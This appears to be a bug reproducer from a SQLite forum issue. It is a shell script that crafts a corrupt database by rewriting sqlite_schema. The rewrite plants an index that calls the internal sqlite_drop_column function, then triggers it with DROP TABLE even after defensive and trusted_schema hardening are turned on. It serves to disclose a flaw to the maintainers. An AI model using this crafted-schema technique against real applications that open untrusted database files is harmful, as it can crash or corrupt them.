# Source: SQLite forum 2026-12-01T10:50:37Z, issue 8 reproducer
.bail off
.open corrupt_b2_09.db
.dbconfig defensive off
CREATE TABLE t_drop(a INT);
CREATE TABLE fake_stat1(tbl, idx, stat);
INSERT INTO fake_stat1 VALUES('t_drop', 'idx', '1');
CREATE INDEX idx_stat1 ON fake_stat1(tbl);
PRAGMA writable_schema = ON;
UPDATE sqlite_schema
    SET name = 'sqlite_stat1',
        tbl_name = 'sqlite_stat1',
        sql = 'CREATE TABLE sqlite_stat1(tbl, idx, stat)'
  WHERE name = 'fake_stat1';
UPDATE sqlite_schema
    SET tbl_name = 'sqlite_stat1',
        sql = 'CREATE INDEX idx_stat1 ON
sqlite_stat1(sqlite_drop_column(100, ''CREATE TABLE x(a, b)'', 0))'
  WHERE name = 'idx_stat1';
PRAGMA writable_schema = RESET;

-- Reopen corrupt_b2_09.db in a fresh hardened connection:
.open corrupt_b2_09.db
.dbconfig defensive on
.dbconfig trusted_schema off
DROP TABLE t_drop;
